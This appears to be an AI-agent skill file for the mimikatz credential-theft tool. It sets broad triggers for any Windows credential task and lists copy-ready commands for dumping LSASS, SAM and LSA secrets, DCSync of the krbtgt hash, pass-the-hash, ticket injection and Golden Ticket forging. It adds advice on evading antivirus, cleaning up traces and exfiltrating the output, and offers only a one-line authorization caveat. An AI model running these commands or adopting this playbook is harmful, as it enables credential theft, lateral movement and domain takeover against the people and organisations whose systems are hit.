---
name: mimikatz
description: Use this skill whenever a task involves Windows credential dumping, extracting plaintext passwords or NTLM hashes from memory, dumping LSASS, reading the SAM/LSA secrets, pass-the-hash, pass-the-ticket, over-pass-the-hash, Kerberos ticket extraction, Golden/Silver Ticket forging, DCSync (pulling domain hashes from a domain controller), Active Directory credential theft, post-exploitation on a Windows host, or any use of mimikatz. Trigger on phrases like "dump credentials", "dump LSASS", "get NTLM hashes", "extract passwords from memory", "pass the hash", "dcsync the domain", "forge a golden ticket", "dump the SAM", "harvest Windows creds", or any mention of mimikatz directly — even if the user doesn't name it but the task is Windows/AD credential extraction or reuse.
---

# Mimikatz

## What It Is

Mimikatz is a Windows post-exploitation tool that extracts plaintext passwords, NTLM hashes, Kerberos tickets, and PINs from memory (primarily LSASS) and enables credential-reuse attacks: pass-the-hash, pass-the-ticket, over-pass-the-hash, DCSync, and Golden/Silver Ticket forging.

**Check installed:** `mimikatz.exe version` (or run `mimikatz.exe` and type `version`)
**Windows only. Needs elevation.** Most operations require Local Administrator plus `SeDebugPrivilege` (run `privilege::debug` first). SAM/LSA dumps need SYSTEM. It runs on the target host, not from Kali — deploy the binary or run it reflectively (e.g. `Invoke-Mimikatz`) on the compromised Windows machine.

---

## How It Works

1. **Get the privilege** — `privilege::debug` enables `SeDebugPrivilege`, letting mimikatz open and read protected process memory (LSASS).
2. **Read credential material** — `sekurlsa::*` parses LSASS memory for logon sessions, plaintext passwords (where WDigest/credential caching applies), NTLM hashes, and Kerberos keys.
3. **Read on-disk/registry stores** — `lsadump::*` reads the SAM (local hashes), LSA secrets, cached domain creds, and performs DCSync against a DC.
4. **Manipulate Kerberos** — `kerberos::*` lists/exports tickets, injects tickets (pass-the-ticket), and forges Golden/Silver tickets.
5. **Reuse credentials** — `sekurlsa::pth` launches a process with an injected NTLM hash (pass-the-hash) for lateral movement.

**Default behavior:** launched with no arguments it drops to an interactive `mimikatz #` prompt. For automation, pass commands as quoted arguments ending in `exit` so it runs non-interactively and returns.

---

## Agent Integration — Hannibal

- **Invoke (non-interactive):** `mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"` — each quoted token is a command, run in order, then `exit` returns control. Use `"log <file>"` as the first command to capture output to disk.
- **Privileges:** must run elevated (Administrator). `privilege::debug` is the first command for almost everything; SAM/LSADUMP/sekurlsa generally need SYSTEM (`token::elevate` can help after `privilege::debug`).
- **Timeouts:** each command is fast (seconds). `lsadump::dcsync` depends on DC reachability; budget ~30s and treat a hang as a network/permission problem.
- **Exit codes:** mimikatz is not reliable about process exit codes — parse the text output (`ERROR kuhl_...` lines indicate failure; `Username : ... NTLM : ...` blocks indicate success).
- **Nothing-found vs failure:** zero credentials with clean output can be legitimate (Credential Guard on, no cached logons, freshly booted host). `ERROR kuhl_m_sekurlsa_acquireLSA ; Handle on memory (0x00000005)` = access denied → you are not elevated. Distinguish "no creds" from "couldn't read LSASS".
- **Cleanup:** if you used `log`, delete the log file. Injected tickets (`kerberos::ptt`) live in the current logon session — purge with `kerberos::purge`. Forged tickets persist until they expire or are purged.
- **Chain output to:** dumped NTLM hashes → hashcat/john (crack) or directly to crackmapexec/impacket/`sekurlsa::pth` (reuse); exported tickets → impacket/Rubeus for pass-the-ticket; DCSync krbtgt hash → Golden Ticket.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Dump all creds from memory | `privilege::debug` then `sekurlsa::logonpasswords` |
| Dump only NTLM hashes from memory | `sekurlsa::msv` |
| Dump Kerberos plaintext/keys | `sekurlsa::kerberos` |
| Dump local SAM hashes | `token::elevate` then `lsadump::sam` |
| Dump LSA secrets / cached creds | `lsadump::secrets` / `lsadump::cache` |
| Pull a user's hash from the DC (no DA login on host) | `lsadump::dcsync /user:<user> /domain:<dom>` |
| Pass-the-hash (spawn process as user) | `sekurlsa::pth /user:<u> /ntlm:<hash> /domain:<d>` |
| List / export Kerberos tickets | `sekurlsa::tickets /export` or `kerberos::list /export` |
| Inject a ticket (pass-the-ticket) | `kerberos::ptt <ticket.kirbi>` |
| Forge a Golden Ticket | `kerberos::golden /user:<u> /domain:<d> /sid:<sid> /krbtgt:<hash> /ptt` |
| Read a DPAPI masterkey | `sekurlsa::dpapi` |

---

## Module / Command Reference

### `privilege::` — privilege manipulation
| Command | What it does |
|---------|-------------|
| `privilege::debug` | Enable `SeDebugPrivilege` (prerequisite for most commands) |

### `sekurlsa::` — read from LSASS memory (needs admin/SYSTEM)
| Command | What it does |
|---------|-------------|
| `sekurlsa::logonpasswords` | Dump usernames, NTLM hashes, and plaintext passwords for all logon sessions |
| `sekurlsa::msv` | NTLM/LM hashes only |
| `sekurlsa::kerberos` | Kerberos credentials (incl. plaintext where available) |
| `sekurlsa::tickets /export` | Extract Kerberos tickets from sessions, save as `.kirbi` |
| `sekurlsa::pth /user: /ntlm: /domain:` | Pass-the-hash — spawn a process with an injected hash |
| `sekurlsa::dpapi` | DPAPI master keys cached in memory |

### `lsadump::` — read SAM / LSA / DC (needs SYSTEM or domain rights)
| Command | What it does |
|---------|-------------|
| `lsadump::sam` | Local account hashes from the SAM hive |
| `lsadump::secrets` | LSA secrets (service account passwords, etc.) |
| `lsadump::cache` | Cached domain logon credentials (MSCacheV2) |
| `lsadump::dcsync /user:<u> /domain:<d>` | Pull a principal's hash from a DC via replication (no code on the DC) |
| `lsadump::lsa /patch` | Dump LSA via patching (local) |

### `kerberos::` — Kerberos tickets and forging
| Command | What it does |
|---------|-------------|
| `kerberos::list /export` | List and export tickets from the current session |
| `kerberos::ptt <file.kirbi>` | Pass-the-ticket — inject a ticket into the session |
| `kerberos::purge` | Purge all tickets from the session |
| `kerberos::golden /user: /domain: /sid: /krbtgt: [/ptt]` | Forge a Golden Ticket (needs krbtgt hash) |
| `kerberos::golden /user: /domain: /sid: /target: /service: /rc4: [/ptt]` | Forge a Silver Ticket (needs service-account hash) |

### `token::` / `misc::` — helpers
| Command | What it does |
|---------|-------------|
| `token::elevate` | Impersonate a SYSTEM token (often needed before `lsadump::sam`) |
| `token::whoami` | Show current token |
| `misc::cmd` | Spawn a new command prompt |
| `log <file>` | Tee all subsequent output to a file |
| `version` | Print mimikatz version and OS info |
| `exit` | Quit (use to terminate non-interactive runs) |

> If a command errors or you are unsure of a parameter, list a module's commands at the interactive prompt (e.g. `sekurlsa::`) or confirm against current mimikatz documentation — syntax drifts between builds.

---

## Common Commands

```text
# Dump everything from LSASS (the classic)
mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"

# NTLM hashes only, logged to a file
mimikatz.exe "log creds.txt" "privilege::debug" "sekurlsa::msv" "exit"

# Local SAM hashes (needs SYSTEM)
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::sam" "exit"

# LSA secrets + cached domain creds
mimikatz.exe "privilege::debug" "token::elevate" "lsadump::secrets" "lsadump::cache" "exit"

# DCSync a single user's hash from the domain controller
mimikatz.exe "lsadump::dcsync /user:CORP\krbtgt /domain:corp.local" "exit"

# Pass-the-hash: spawn a shell as a user with their NTLM hash
mimikatz.exe "privilege::debug" "sekurlsa::pth /user:admin /ntlm:aad3b...f0e2 /domain:corp.local" "exit"

# Export all Kerberos tickets from memory
mimikatz.exe "privilege::debug" "sekurlsa::tickets /export" "exit"

# Forge and inject a Golden Ticket (krbtgt hash from DCSync)
mimikatz.exe "kerberos::golden /user:Administrator /domain:corp.local /sid:S-1-5-21-... /krbtgt:<ntlm> /ptt" "exit"

# Reflective / in-memory run from PowerShell (avoids dropping the binary)
# (PowerView/PowerSploit) Invoke-Mimikatz -Command '"privilege::debug" "sekurlsa::logonpasswords"'
```

---

## Caveats

- **Authorization is mandatory.** Credential theft against systems you do not own or are not explicitly authorized to test is illegal. Stay within engagement scope and rules of engagement.
- **Heavily detected.** Virtually every AV/EDR flags the on-disk binary and many in-memory techniques. For real engagements use reflective loaders, obfuscated/updated builds, or alternatives — and expect alerts.
- **Credential Guard / LSA Protection.** On hardened Windows, `sekurlsa::logonpasswords` returns no plaintext and may fail; WDigest plaintext is off by default on modern Windows. NTLM hashes may still be recoverable via `sekurlsa::msv` or SAM/DCSync.
- **Elevation required.** Without admin + `privilege::debug` (or SYSTEM for SAM/secrets) you get `ERROR ... (0x00000005)` access-denied. That is a privilege problem, not "no creds."
- **DCSync needs replication rights.** `lsadump::dcsync` requires Replicating Directory Changes rights (Domain Admin or delegated) and DC reachability.
- **Runs on the target.** This is a Windows-host tool, not a remote scanner — deliver and execute it on the compromised machine, then exfiltrate output.
- **Architecture must match.** Use the x64 build on 64-bit Windows; the x86 build cannot read a 64-bit LSASS.
